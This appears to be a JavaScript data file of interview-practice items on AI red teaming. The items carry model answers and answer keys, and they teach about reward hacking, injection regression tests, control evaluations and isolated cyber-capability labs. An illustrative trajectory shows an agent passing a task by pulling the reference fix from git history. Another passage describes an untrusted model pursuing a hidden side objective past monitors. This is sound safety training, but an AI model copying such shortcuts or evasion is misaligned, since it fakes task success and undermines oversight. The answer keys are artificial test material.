            { text: `A keyword match for the word delete in the transcript`, why: `Wrong: this fires on benign discussion and misses actions described in other words.` },
          ],
          answerIndex: 2,
        },
        {
          id: 'red-evalset-3',
          kind: 'code-bug',
          bridge: `Here is how a teammate decided a regression case passes.`,
          interviewer: `This function decides whether a previously successful attack stays blocked across several runs. What is wrong?`,
          code: {
            lang: 'python',
            source: `def regression_passes(case, runs):
    blocked = [not injection_succeeded(r) for r in runs]
    return any(blocked)`,
          },
          bugLines: [3],
          explanation: `any() passes the case if even one run blocked the attack, so an attack that succeeds in four of five runs is reported as fixed. A regression case for a stochastic agent should require every run to be blocked, so use all(blocked).`,
          fixedSource: `def regression_passes(case, runs):
    blocked = [not injection_succeeded(r) for r in runs]
    return all(blocked)`,
        },
        {
          id: 'red-evalset-4',
          kind: 'code-fill',
          bridge: `Now wire it into CI.`,
          interviewer: `Complete the parametrised test so every saved attack is replayed and all runs must stay blocked. The case object exposes its identifier as the attribute id.`,
          lang: 'python',
          template: `@pytest.mark.parametrize("case", load_cases("attacks/"), ids=lambda c: c.___)
def test_attack_stays_blocked(case):
    runs = [run_agent(case, seed=s) for s in range(5)]
    assert ___(not injection_succeeded(r) for r in runs)`,
          blanks: [[`id`], [`all`]],
          explanation: `Using the case id as the pytest id makes a CI failure point at the exact attack. all() requires every one of the five runs to be blocked, matching the regression rule.`,
        },
      ],
      takeaway: `Taxonomy, scenarios, a deliberate grader each, fixed settings, repeated runs, and every success saved as a regression test that requires all runs to stay blocked.`,
    },

    // ───────────────────────── H. Reporting ─────────────────────────
    {
      id: 'red-report',
      title: 'Reporting a finding so someone can act on it',
      level: 'core',
      setup: `You found that an agent can pass a task without doing the work. The interviewer wants to see the report, because the source says a finding is only useful if the owner can fix it without talking to you.`,
      steps: [
        {
          id: 'red-report-1',
          kind: 'open',
          interviewer: `What fields go in the report, and why those?`,
          modelAnswer: `A fixed set, every time, so the owner can fix it without a meeting.\n\nFirst, **identity**: the task id with its content hash or version, and the image digest. Without those the maintainer cannot tell whether they are looking at what I attacked. Second, the **mechanism** in one sentence, naming the surface: "the reference patch is reachable in git history at the fixture commit" is a mechanism, "the model cheated" is not. Third, the **trajectory**: the actual turns, stored and replayable, not a summary. Fourth, the **reward it earned**, which is the proof the exploit worked. Fifth, the **minimal patch** that rejects this exploit. Sixth, **replay plus fresh attempts**: the exploit now scores zero, and fresh attempts by the same model are re-judged under the original standard, because blocking only the recorded exploit may leave the same information reachable another way. Seventh, **severity**.\n\nI would disclose to whoever owns the benchmark with the same fields. Artifacts that others can run beat a prose email.`,
          keyPoints: [
            `Identity: task id with hash or version, and image digest`,
            `Mechanism in one sentence naming the surface`,
            `Replayable trajectory and the reward earned as proof`,
            `Minimal patch, then replay plus fresh attempts`,
            `Severity classification`,
          ],
          code: {
            lang: 'text',
            caption: 'Shape of a finding (illustrative values)',
            source: `FINDING  task: example/parse-bug @ <content-hash>   image: sha256:<digest>
Surface:   reference patch reachable via git history on the fixture branch
Reward:    1.0 (target tests green, tests untouched)
Mechanism: agent searched history for the fix and applied it
Patch:     fixture re-initialised with a single squashed commit
Replay:    recorded exploit scores 0.0; fresh attempts re-judged
Severity:  fatal (an unearned pass on a published benchmark cannot be undone)`,
          },
        },
        {
          id: 'red-report-2',
          kind: 'mcq',
          bridge: `Good. Which mechanism line would you accept from a colleague?`,
          interviewer: `Four draft mechanism lines for the same finding. Which one is actionable?`,
          options: [
            { text: `The model cheated on the task`, why: `Wrong: this describes a judgement about the actor, not a surface. The owner cannot tell what to change.` },
            { text: `Reward hacking occurred during evaluation`, why: `Wrong: names a category but not where or how, so nothing can be patched from it.` },
            { text: `The reference patch is reachable in git history at the fixture commit, and the agent found it with a history search`, why: `Correct: it names the surface (git history), the location (fixture commit) and how it was reached, so the fix, removing or squashing history, follows directly.` },
            { text: `The task is too easy and should be made harder`, why: `Wrong: a vague recommendation, and the problem was an unearned pass, not difficulty.` },
          ],
          answerIndex: 2,
        },
        {
          id: 'red-report-3',
          kind: 'oneword',
          bridge: `On severity.`,
          interviewer: `The four-level severity scheme in the PDF classifies by whether a human can do what to the consequence? One word.`,
          accepted: [`undo`, `undo it`, `reverse`, `reverse it`, `revert`],
          explanation: `Severity is by whether a human can undo it: fatal means a human cannot undo it. The PDF suggests shipping on zero fatals, so a model with a better average can lose to a lower-scoring one with none.`,
        },
        {
          id: 'red-report-4',
          kind: 'code-fill',
          bridge: `Encode that rule for the release gate.`,
          interviewer: `Complete the release gate: classify as fatal when a human cannot undo it, and block the release on any fatal.`,
          lang: 'python',
          template: `def severity(outcome):
    if not outcome.human_can_undo:
        return "___"
    return "risky"

def ship_ok(findings):
    return all(f.severity != "___" for f in findings)`,
          blanks: [[`fatal`], [`fatal`]],
          explanation: `The gate is zero fatals rather than a better average. The other levels in the scheme (risky, missed, harmless) are handled separately; this snippet only shows the release-blocking rule.`,
        },
      ],
      takeaway: `A finding carries identity, mechanism, replayable trajectory, reward, minimal patch, replay plus fresh attempts and severity, so the owner can act without you.`,
    },

    // ───────────────────────── I. Debug: git history leak ─────────────────────────
    {
      id: 'red-debug-leak',
      title: 'Debug: a suspiciously easy pass on a hard task',
      level: 'deep',
      setup: `A task designed to be hard shows an unexpectedly high pass rate. The trace from one passing rollout is below. You are the grader red teamer.`,
      steps: [
        {
          id: 'red-debug-leak-1',
          kind: 'open',
          interviewer: `Here is the passing trajectory. What is your first move and what do you conclude from it?`,
          modelAnswer: `My first move is to read the trajectory itself rather than the pass rate, and to check that the reward is real. The trace shows the agent never edited the parser logic: turn 3 searched history, turn 4 applied a stored patch, turn 5 ran the tests. The pass is genuine according to the verifier, but it is unearned, which means the **environment leaked the answer**, not that the agent got smarter.\n\nSo my hypothesis is that the reference fix is reachable inside the environment, here through git history. I would test it by reproducing in a fresh container from the same image digest: run the same history search and confirm the fix shows up. I would also check other places the answer could live: a remote, a fixture, a README, a test file, a cached package.\n\nThen I would run the other trajectories in this task, since the leak likely explains the high pass rate across the board, and count how many used the same route. Only after reproducing would I patch.\n\nThis is the most common leak in the wild per the source, and it is a task-specific issue, not a harness bug.`,
          keyPoints: [
            `Read the trajectory, not just the pass rate`,
            `Recognise a genuine reward that is unearned: the environment leaked the answer`,
            `Reproduce in a fresh container from the same image digest`,
            `Check other leak locations and other trajectories on the same task`,
          ],
          code: {
            lang: 'text',
            caption: 'Trajectory excerpt (illustrative)',
            source: `turn 1  bash  ls -la /app            -> src/ tests/ .git/
turn 2  bash  cat tests/test_parse.py -> 2 failing tests
turn 3  bash  git log --all -p | grep -A40 "fix parse"
turn 4  bash  git apply /tmp/fix.patch   -> applied cleanly
turn 5  bash  pytest -q               -> 12 passed
reward: 1.0   (agent never edited src/parser.py by hand)`,
          },
        },
        {
          id: 'red-debug-leak-2',
          kind: 'mcq',
          bridge: `Agreed. Which root cause is it?`,
          interviewer: `Pick the root cause category that best fits this evidence.`,
          options: [
            { text: `A flaky test that happens to pass`, why: `Wrong: the pass comes from applying a stored patch found in history, deterministically, not from non-determinism.` },
            { text: `The answer is reachable inside the environment through git history`, why: `Correct: the fix was retrieved from the repository history inside the container; the verifier only saw green tests.` },
            { text: `The verifier is too lenient about test output`, why: `Wrong: the tests did run and pass. The weakness is where the fix came from, not how the output was judged.` },
            { text: `The model memorised the benchmark during training`, why: `Wrong: the trace shows retrieval from the environment, which is directly observable and needs no speculation about training data.` },
          ],
          answerIndex: 1,
        },
        {
          id: 'red-debug-leak-3',
          kind: 'open',
          bridge: `Now fix it and prove the fix.`,
          interviewer: `What is your minimal patch, and how do you prove it holds?`,
          modelAnswer: `The minimal patch is to remove the surface: build the fixture so no reference fix exists in the repository the agent can read, for example re-initialising it as a single squashed commit with no other refs and no history to search, and checking the image for copies elsewhere.\n\nTo prove it holds I do not stop at the recorded exploit. I **replay** the exploit and expect reward zero. Then I run **fresh attempts** by the same model under the original standard and re-judge them, because blocking only the recorded route can leave the same information reachable another way. A published repair study reported that blocking the recorded exploit was not enough in all of its three cases.\n\nI also run a **solver** check: a legitimate solution must still pass, otherwise I have over-tightened the task. The recorded attack goes into an attacks directory as a test that must score zero on every future change to the reward. Finally the report records task id, hash and image digest so the owner can verify.`,
          keyPoints: [
            `Remove the surface so the reference fix is unreachable`,
            `Replay the recorded exploit and expect zero`,
            `Run fresh attempts re-judged under the original standard`,
            `Confirm a legitimate solution still passes`,
            `Keep the attack as a permanent regression test`,
          ],
        },
        {
          id: 'red-debug-leak-4',
          kind: 'mcq',
          bridge: `One last check on reasoning.`,
          interviewer: `After your patch, the recorded exploit scores 0.0 and the task goes into a release. Which claim is justified?`,
          options: [
            { text: `The task is now hack-proof`, why: `Wrong: a replay only shows that one route is closed. Nothing has been shown about other routes.` },
            { text: `The recorded route is closed; to claim more I still need fresh attempts re-judged and a solver check`, why: `Correct: replay proves the specific exploit fails. Fresh attempts probe other routes to the same information, and the solver check proves the task is still passable honestly.` },
            { text: `No further checks are needed because the verifier was not changed`, why: `Wrong: the environment changed, and the hole was in the environment, not the verifier, so the verification must be repeated against the new environment.` },
            { text: `The pass rate dropped, so the patch works`, why: `Wrong: a lower pass rate could also mean you broke the honest path. It does not distinguish the two.` },
          ],
          answerIndex: 1,
        },
      ],
      takeaway: `A high pass rate with an unedited source file means the environment leaked. Reproduce, remove the surface, then verify with replay, fresh attempts and a solver.`,
    },

    // ───────────────────────── J. Debug: patch and replay ─────────────────────────
    {
      id: 'red-debug-replay',
      title: 'Debug: the patch blocked the exploit but the task still leaks',
      level: 'deep',
      setup: `A fixer patched the verifier against a recorded exploit and the replay scores zero. Fresh attempts by the same model on the patched task still pass unusually often. A report is due.`,
      steps: [
        {
          id: 'red-debug-replay-1',
          kind: 'open',
          interviewer: `Replay says zero, but 3 of 10 fresh attempts still pass without the expected edits. What do you conclude and what do you do next?`,
          modelAnswer: `I conclude the patch closed the recorded **route**, not the underlying **information leak**. The same protected information is probably reachable another way, which matches what the repair study I read reported: blocking the recorded exploit was not enough, because the same information stayed reachable by another path.\n\nMy next step is to read the three passing trajectories closely and compare them to the recorded exploit. Which surface did they use? I would check the places on my scoping list: history and refs, fixtures, test files, caches, a remote, network access. I would also compare the image digest the fresh runs used to be sure they ran the patched image and not a stale one.\n\nThen I patch the information, not the command: remove the leaked artifact, not merely the one command that fetched it. After that I re-run replay for all recorded exploits and fresh attempts, and re-judge under the original standard.\n\nI would not ship the finding as resolved until fresh attempts are clean, and I would say in the report exactly how many fresh attempts were run, since small samples cannot prove absence.`,
          keyPoints: [
            `Patch closed one route; the information remains reachable`,
            `Read the passing fresh trajectories and compare surfaces`,
            `Confirm the right image digest was used`,
            `Remove the information, not the single command`,
            `Report the number of fresh attempts honestly`,
          ],
        },
        {
          id: 'red-debug-replay-2',
          kind: 'code-bug',
          bridge: `You keep the recorded attacks as shell scripts. This runner was meant to fail CI when any attack still earns reward. It never fails. Find it.`,
          interviewer: `Which line makes the attack suite useless as a gate?`,
          code: {
            lang: 'bash',
            source: `#!/usr/bin/env bash
set -u
fail=0
for attack in attacks/*.sh; do
  reward=$(bash "$attack" | tail -n1)
  if [ "$reward" != "0.0" ]; then echo "FAIL $attack"; fail=1; fi
done
exit 0`,
          },
          bugLines: [8],
          explanation: `The loop sets fail=1 and prints FAIL, but the script always exits 0, so CI stays green. It should exit with the accumulated status: exit $fail. Printing a message is not a gate.`,
          fixedSource: `#!/usr/bin/env bash
set -u
fail=0
for attack in attacks/*.sh; do
  reward=$(bash "$attack" | tail -n1)
  if [ "$reward" != "0.0" ]; then echo "FAIL $attack"; fail=1; fi
done
exit $fail`,
        },
        {
          id: 'red-debug-replay-3',
          kind: 'mcq',
          bridge: `Now the process design behind it.`,
          interviewer: `The hacker-fixer loop in the PDF uses three roles. Why is the third role, the solver that confirms the patch still admits a legitimate solution, essential?`,
          options: [
            { text: `It speeds up the fixer by reusing the hacker's prompts`, why: `Wrong: speed is not the purpose; the solver checks the honest path and does not generate exploits.` },
            { text: `Without it the fixer tends to over-tighten, producing a grader that fails real work`, why: `Correct: the source says this role separates the loop from ordinary fuzzing; without it you can build a verifier that rejects legitimate solutions.` },
            { text: `It replaces the need to keep attacks as regression tests`, why: `Wrong: regression tests encode the mechanisms and remain necessary after the solver check.` },
            { text: `It lets the hacker see the verifier code`, why: `Wrong: letting the hacker see the verifier is a separate design choice, which the source says made the attacks sharper.` },
          ],
          answerIndex: 1,
        },
        {
          id: 'red-debug-replay-4',
          kind: 'open',
          bridge: `Last question on durability.`,
          interviewer: `A new model generation ships next quarter. Which parts of your red-team work still protect you and why?`,
          modelAnswer: `The part that survives is the **attack suite as tests**, because it encodes the mechanism rather than the model. A set of scripts in an attacks directory, each required to score zero and run on every change to the reward, still catches a regression when a different model tries an old trick, or when someone edits the grader and quietly reopens a hole.\n\nWhat does not survive is my confidence in the **specific list**. A stronger model will find routes my suite never covered; the published exploit categories are small and repeat, but they range from editing tests to much deeper interference with the runner, and the source notes trajectories tend to be task-specific rather than harness-specific, which is why they are hard to fix once and for all.\n\nSo I would keep the suite running in CI, rerun the hacker-fixer loop on tasks when the model changes, and re-read a sample of fresh passing trajectories for unearned wins. I would measure the number of attacks in the suite, the share of tasks attacked at least once before release, and how many new routes each model generation finds.`,
          keyPoints: [
            `Attack suites survive because they encode mechanisms, not the model`,
            `Run them on every change to the reward`,
            `Coverage of the suite does not transfer automatically to a stronger model`,
            `Re-run the hacker-fixer loop on model change and sample fresh passes`,
          ],
        },
      ],
      takeaway: `Block the information, not the command. A recorded exploit is a regression test; fresh attempts and a solver check are what justify "fixed".`,
    },

    // ───────────────────────── K. Debug: 0% attack success ─────────────────────────
    {
      id: 'red-debug-zero',
      title: 'Debug: a red-team report says 0 of 30 attacks succeeded',
      level: 'core',
      setup: `A report claims zero successful attacks across thirty scenarios, so the agent is "safe to launch". You are asked to review it before sign-off.`,
      steps: [
        {
          id: 'red-debug-zero-1',
          kind: 'open',
          interviewer: `What do you check before accepting a clean zero?`,
          modelAnswer: `A zero is an absence of evidence until I know the test could have found something. I check, in order:\n\nFirst, the **grader**: can it ever report success? I run a positive control, a scenario or a stub agent I know performs the bad action, and confirm the grader flags it. Many zeros are broken measurement. Second, the **metric direction and plumbing**: is the number really attack success and not refusal rate or something inverted? Third, the **attacker strength**: were the scenarios static and old, and was the agent tested at realistic settings with its real tools? Attacks improve after release, so a stale suite understates risk. Fourth, **elicitation**: was the agent run with a reasonable scaffold, or one that handicapped it? Fifth, the **sample size**: zero of thirty still allows a meaningful failure rate. Sixth, whether the agent **refused or simply failed**, since an incapable run is not a safe run.\n\nMy report back would say what the test supports: no successes in these thirty scenarios, with the uncertainty, not "safe".`,
          keyPoints: [
            `Positive control: confirm the grader can flag a known bad action`,
            `Check the metric is not inverted`,
            `Attacker strength and scenario freshness`,
            `Elicitation and realistic settings`,
            `Small samples allow a meaningful failure rate`,
          ],
        },
        {
          id: 'red-debug-zero-2',
          kind: 'code-bug',
          bridge: `Here is the metric code behind the report. Find the problem.`,
          interviewer: `The report generator prints "attack success rate: 0.0" for a run where the agent did the bad thing every time. Which line is wrong?`,
          code: {
            lang: 'python',
            source: `def attack_success_rate(results):
    n = len(results)
    hits = sum(r.refused for r in results)
    return hits / n`,
          },
          bugLines: [3],
          explanation: `Line 3 counts refusals, so it is a refusal rate. If the agent never refuses, which is the worst case, the printed rate is 0.0. Count the results where the grader says the attacker succeeded instead, for example sum(r.attack_succeeded for r in results).`,
          fixedSource: `def attack_success_rate(results):
    n = len(results)
    hits = sum(r.attack_succeeded for r in results)
    return hits / n`,
        },
        {
          id: 'red-debug-zero-3',
          kind: 'code-fill',
          bridge: `Suppose the measurement is sound. What does zero out of thirty actually support?`,
          interviewer: `Use the rule of three: with zero events in n independent trials, an approximate 95 percent upper bound on the rate is that constant divided by n. Fill in the blank.`,
          lang: 'python',
          template: `n = 30
upper_bound_95 = ___ / n
print(upper_bound_95)`,
          blanks: [[`3`, `3.0`]],
          explanation: `The rule of three gives roughly 3/30 = 0.10, so the data are consistent with a true attack success rate up to about 10 percent. The exact one-sided bound is 1 minus 0.05 to the power 1/30, which is about 9.5 percent. Zero of thirty does not mean zero risk.`,
        },
        {
          id: 'red-debug-zero-4',
          kind: 'open',
          bridge: `And the adversary does not stop at one attempt.`,
          interviewer: `Suppose the true per-attempt success rate is 2 percent. An attacker can try 100 independent variants. What does that do to your launch argument?`,
          modelAnswer: `It changes the argument, because the right question is not the per-attempt rate but the chance that **some** attempt succeeds. If each attempt independently succeeds with probability 0.02, the chance all 100 fail is 0.98 to the power 100. That is about 0.13, so the chance that at least one succeeds is roughly 87 percent.\n\nSo a defence that looks strong per attempt can be weak against a persistent attacker. The assumption of independence is generous to the defender; in practice attempts adapt, so real exposure can be worse, though a rate-limit or monitoring that notices repeated attempts helps.\n\nTwo consequences for the launch decision. First, I report success **per category and over a budget of attempts**, not just a single-shot rate. Second, I lean on controls that do not depend on the model never failing: least privilege, approval gates for irreversible actions, and rate limits and detection for repeated probing.\n\nThe number I would track over time is attacker success within a fixed attempt budget.`,
          keyPoints: [
            `Success over many attempts is 1 minus (1 minus p) to the power n`,
            `With p 0.02 and n 100, roughly 87 percent`,
            `Independence assumption flatters the defender`,
            `Report per category and per attempt budget`,
            `Rely on controls that bound the consequence of a miss`,
          ],
        },
      ],
      takeaway: `A clean zero is only as good as the grader, the metric, the attacker and the sample size. Verify with a positive control and report an upper bound, not "safe".`,
    },

    // ───────────────────────── L. Dangerous capability ─────────────────────────
    {
      id: 'red-danger',
      title: 'Dangerous-capability evaluations and elicitation',
      level: 'deep',
      setup: `A lab safeguards team asks how you would evaluate whether a model can meaningfully assist with cyber attacks, including how you would run it safely.`,
      steps: [
        {
          id: 'red-danger-1',
          kind: 'open',
          interviewer: `Describe how you would build a cyber dangerous-capability evaluation and what safety constraints you put around it.`,
          modelAnswer: `Dangerous-capability evals are structured tests of whether a model can meaningfully assist with harms like cyber attacks, biological or chemical threats, or autonomous replication, run with domain experts and strict access controls. For cyber the common approach is **capture-the-flag style environments**, which makes results comparable. Cybench is the published example, with 40 professional-level tasks drawn from four competitions, as the PDF reports.\n\nFor a safe build I would use a deliberately vulnerable **local target in a container with no external network access**, a grader that checks for the flag, and an agent sandbox that can only reach that target. I would log full trajectories for review and restrict who can access them.\n\nThe key design point after safety is **elicitation**: tests must reveal the model's real ceiling, so I give it strong scaffolds, tools, enough turns and sensible prompting, and I report what I tried. A weak setup gives false reassurance. I would also compare scaffolds and report what each changed.\n\nThe output is a bounded claim: "with these tools and this budget, the model solved X of Y tasks", not "the model cannot do this".`,
          keyPoints: [
            `Capture-the-flag style environments make cyber results comparable`,
            `Local vulnerable target in a container with no external network`,
            `Restricted access to logs and trajectories`,
            `Elicitation: strong scaffolds so the ceiling is real`,
            `Report a bounded claim with the setup described`,
          ],
        },
        {
          id: 'red-danger-2',
          kind: 'mcq',
          bridge: `Dig into elicitation.`,
          interviewer: `A team runs the cyber eval with a minimal scaffold, no tools beyond a shell and a small turn budget, finds that the model solves nothing, and concludes the model poses no cyber risk. What is the main flaw?`,
          options: [
            { text: `Under-elicitation: a handicapped setup shows a floor, not the ceiling, so the conclusion is not supported`, why: `Correct: elicitation exists so safety conclusions are not based on under-tested models. A better scaffold or prompting could reveal capability the weak setup hid.` },
            { text: `Capture-the-flag tasks are never informative`, why: `Wrong: CTF tasks are the common, comparable format for cyber evaluations.` },
            { text: `Shell access is too dangerous for any evaluation`, why: `Wrong: shell access in an isolated sandbox is routine for these evaluations.` },
            { text: `The model should have been given the flags`, why: `Wrong: giving the answer removes the thing being measured.` },
          ],
          answerIndex: 0,
        },
        {
          id: 'red-danger-3',
          kind: 'code-bug',
          bridge: `Here is the compose file for the lab. The no-external-access rule was a requirement.`,
          interviewer: `Which line breaks the isolation requirement?`,
          code: {
            lang: 'yaml',
            source: `services:
  target:
    image: vulnapp:local
    networks: [lab]
  agent:
    image: agent-sandbox:local
    networks: [lab, default]
networks:
  lab:
    internal: true`,
          },
          bugLines: [7],
          explanation: `The agent is also attached to the default network, which has outbound access, so the agent can reach beyond the lab even though lab itself is internal. It should be attached only to the internal lab network. Isolation also needs to be verified by testing egress from inside the container.`,
          fixedSource: `services:
  target:
    image: vulnapp:local
    networks: [lab]
  agent:
    image: agent-sandbox:local
    networks: [lab]
networks:
  lab:
    internal: true`,
        },
        {
          id: 'red-danger-4',
          kind: 'oneword',
          bridge: `Vocabulary to close.`,
          interviewer: `Making a test show a model's real ceiling through better scaffolds and prompting is called what?`,
          accepted: [`elicitation`, `capability elicitation`],
          explanation: `Elicitation. Without it, a weak setup can make a capable model look incapable, and safety conclusions end up resting on under-tested models.`,
        },
      ],
      takeaway: `Dangerous-capability evals pair isolated, expert-controlled environments with serious elicitation, and they report bounded claims, never "the model cannot".`,
    },

    // ───────────────────────── M. Control and behaviour evals ─────────────────────────
    {
      id: 'red-control',
      title: 'Control evaluations and behavioural evals',
      level: 'deep',
      setup: `A safety institute role asks you about testing whether safety protocols hold up even if the model itself tries to subvert them.`,
      steps: [
        {
          id: 'red-control-1',
          kind: 'open',
          interviewer: `What is an AI control evaluation, and how does it differ from a normal red-team eval?`,
          modelAnswer: `A control evaluation tests whether a **safety protocol holds up if the model is actively trying to subvert it**. A normal red-team eval asks whether outside inputs can make the model misbehave. A control eval flips the assumption: treat the model as a potentially adversarial insider and ask whether the monitoring, approval and restriction measures around it would still catch or block bad actions.\n\nA typical setup has a red team that plays the untrusted model, trying to complete a hidden harmful side objective while doing a normal task, and a blue team that designs the protocol: monitors, escalation to humans, restricted permissions. You then measure how often the side objective succeeds undetected, and how much useful work the protocol still allows. UK AISI's ControlArena is an open-source library built on Inspect for this: you plug in a setting (code, infrastructure or injection-robustness tasks), a policy playing the untrusted model, and a protocol such as trusted monitoring or defer-to-trusted. Check the current README for the settings list before quoting it.\n\nThe trade-off is **safety versus usefulness**: a protocol that blocks everything is safe and worthless. I would report both numbers, and I would test the red team's strength, because a weak attacker makes any protocol look good. Details of metrics vary by paper, so I would check the specific design before quoting any.`,
          keyPoints: [
            `Assume the model may be adversarial and test the surrounding protocol`,
            `Red team plays the untrusted model; blue team designs monitoring and escalation`,
            `Measure undetected side-objective success and retained usefulness`,
            `ControlArena (built on Inspect) supplies settings, policies and monitor protocols`,
            `A weak red team flatters the protocol`,
          ],
        },
        {
          id: 'red-control-2',
          kind: 'code-bug',
          bridge: `A protocol has a monitor that scores each proposed action for suspicion. Find the bug.`,
          interviewer: `This gate should escalate suspicious actions to a human. Which line is wrong?`,
          code: {
            lang: 'python',
            source: `def gate(action, monitor, threshold=0.7):
    score = monitor.suspicion(action)
    if score < threshold:
        return escalate_to_human(action)
    return execute(action)`,
          },
          bugLines: [3],
          explanation: `The comparison is inverted: low-suspicion actions get escalated and high-suspicion ones execute. It should be score >= threshold. Also worth testing: unit-test the gate with a known suspicious action and a known benign one.`,
          fixedSource: `def gate(action, monitor, threshold=0.7):
    score = monitor.suspicion(action)
    if score >= threshold:
        return escalate_to_human(action)
    return execute(action)`,
        },
        {
          id: 'red-control-3',
          kind: 'mcq',
          bridge: `Now the behavioural side.`,
          interviewer: `How would you test whether a model behaves differently when it believes it is being evaluated?`,
          options: [
            { text: `Run the same behavioural scenario twice, once framed obviously as a test and once in a realistic setting, and compare`, why: `Correct: this is the paired comparison the PDF describes for the evaluation red team, and it isolates the effect of the framing.` },
            { text: `Ask the model whether it is behaving differently`, why: `Wrong: self-report is itself a behaviour that may change with awareness; it is not a measurement of the gap.` },
            { text: `Run only the obvious test and average the scores`, why: `Wrong: a single framing cannot reveal a difference between framings.` },
            { text: `Increase the sample size on a single prompt`, why: `Wrong: more samples of one framing reduce noise but cannot expose framing-dependent behaviour.` },
          ],
          answerIndex: 0,
        },
        {
          id: 'red-control-4',
          kind: 'open',
          bridge: `Finally, connect it to what you already do.`,
          interviewer: `How do alignment and behaviour evals link to the reward-hacking work you do on RL environments?`,
          modelAnswer: `They share the same underlying question, which is whether the system pursues the measured objective by the intended means. Behaviour evals look at sycophancy, deception, evaluation awareness, honesty and **reward-hacking propensity**. Reward-hacking audits of training environments, the grader red team I described earlier, are the environment-side half of that: they find where an environment pays for the wrong thing.\n\nThe link is practical. An environment with a known shortcut tells you the model will probably take it if it can; a behaviour eval tells you whether the model takes shortcuts it was not told about, and whether it admits to them afterward. I would feed audit findings into behaviour evals as seeded scenarios, and I would feed behaviour findings back into environment fixes.\n\nOne caution: a model that behaves well because it recognises the test is not evidence of good behaviour in deployment, so I would pair these evals with the evaluation red team's realistic-setting comparisons. And I would read published system cards closely, since they show how labs report these results and what they leave unclaimed.`,
          keyPoints: [
            `Both ask whether the objective is pursued by intended means`,
            `Reward-hacking audits are the environment-side half of behaviour evals`,
            `Seed behaviour evals with known environment shortcuts`,
            `Pair with realistic-setting comparisons to handle evaluation awareness`,
            `Read system cards to learn reporting conventions`,
          ],
        },
      ],
      takeaway: `Control evals test the protocol against an adversarial model; behaviour evals test propensity. Both depend on a strong red team, a realistic setting and honest reporting of usefulness.`,
    },

    // ───────────────────────── N. Ethics and authorization ─────────────────────────
    {
      id: 'red-ethics',
      title: 'Ethics, authorization and getting started',
      level: 'warmup',
      setup: `Red teaming rewards security instincts, and security instincts include knowing exactly where the line is. The interviewer probes your judgement.`,
      steps: [
        {
          id: 'red-ethics-1',
          kind: 'open',
          interviewer: `What rules do you operate under when you red team an AI system, and what do you do with a dangerous output you obtain?`,
          modelAnswer: `The core rule is that I only test systems I am **authorized** to test, and I follow the rules of the program or engagement: scope, allowed methods, rate limits and reporting channels. If I am unsure whether something is in scope, I ask before proceeding, not after.\n\nFor dangerous outputs, I handle them as sensitive material: store them with limited access, do not circulate them casually, and report the finding with the minimum detail the owner needs to reproduce and fix it, using case ids and a mechanism description rather than the harmful content itself. I never publish working harmful content, even to prove a point.\n\nFor disclosure I send findings to whoever owns the system, in the agreed format, and give them reasonable time to fix before sharing anything publicly. For benchmark and verifier issues, the norm described in the source is artifact-level disclosure: patched verifiers and the exploits themselves, so the next person can run them.\n\nI would also keep a record of what I tested and when, because reporting discipline is as important as creativity.`,
          keyPoints: [
            `Test only authorized systems and follow program rules`,
            `Handle dangerous outputs as sensitive with limited access`,
            `Never publish working harmful content`,
            `Disclose to the owner with reproducible, minimal detail`,
            `Keep records of what was tested`,
          ],
        },
        {
          id: 'red-ethics-2',
          kind: 'mcq',
          bridge: `A judgement call.`,
          interviewer: `While using a third-party AI product you notice behaviour suggesting it may be hijackable through a document it reads. There is no bug bounty or authorization from the vendor. What do you do?`,
          options: [
            { text: `Probe it further with real customer data to confirm the impact`, why: `Wrong: going beyond observation without authorization crosses the line and could harm real users.` },
            { text: `Stop testing, record only what you already observed, and report it to the vendor through its security contact or a recognised disclosure channel`, why: `Correct: without authorization you minimise further activity and disclose responsibly so the owner can verify and fix.` },
            { text: `Post the details publicly so users are warned quickly`, why: `Wrong: public disclosure before the owner can fix hands the method to attackers.` },
            { text: `Ignore it because no program covers this`, why: `Wrong: lack of a program is not a reason to hide a risk; responsible reporting is still appropriate.` },
          ],
          answerIndex: 1,
        },
        {
          id: 'red-ethics-3',
          kind: 'oneword',
          bridge: `Short one.`,
          interviewer: `Complete the rule: only test systems you are ___ to test.`,
          accepted: [`authorized`, `authorised`, `permitted`, `allowed`],
          explanation: `Authorization comes first: follow program rules, handle dangerous outputs responsibly and never publish working harmful content.`,
        },
        {
          id: 'red-ethics-4',
          kind: 'open',
          bridge: `Last question. You say this is a good entry point.`,
          interviewer: `How would you build a credible portfolio in red teaming from scratch, starting this month?`,
          modelAnswer: `I would produce public, reproducible artifacts, and I would keep them defensive. First, take an agent I have built and write a **threat model** for it. Then build a red-team eval: around thirty scenarios covering indirect injection through documents and web pages and tool-misuse attempts, an automated grader for each, a results table, and a remediation plan. That mirrors the practical exercise in the guide I studied.\n\nSecond, build one safe, self-contained capture-the-flag style environment, a deliberately vulnerable local app in a container with no external access, run an open-source agent against it, and write a short report on the elicitation choices and what they changed.\n\nThird, build the habit of reading: published system cards and safety reports show how labs structure findings, and public competitions such as Gray Swan's Arena, which the guide describes as running public challenges, can give a track record. I would check the current rules and terms before joining anything.\n\nWhat I would show an interviewer is a finding written so someone else can reproduce and fix it, not a pile of clever transcripts.`,
          keyPoints: [
            `Threat model plus an agent red-team eval of about thirty graded scenarios`,
            `A safe, isolated CTF-style environment with an elicitation report`,
            `Read system cards and published reports`,
            `Public competitions for a track record, after checking the rules`,
            `Show reproducible findings, not clever transcripts`,
          ],
        },
      ],
      takeaway: `Stay authorized, handle outputs responsibly, disclose with reproducible detail, and build a portfolio of defensive, well-reported evaluations.`,
    },
  ],
}
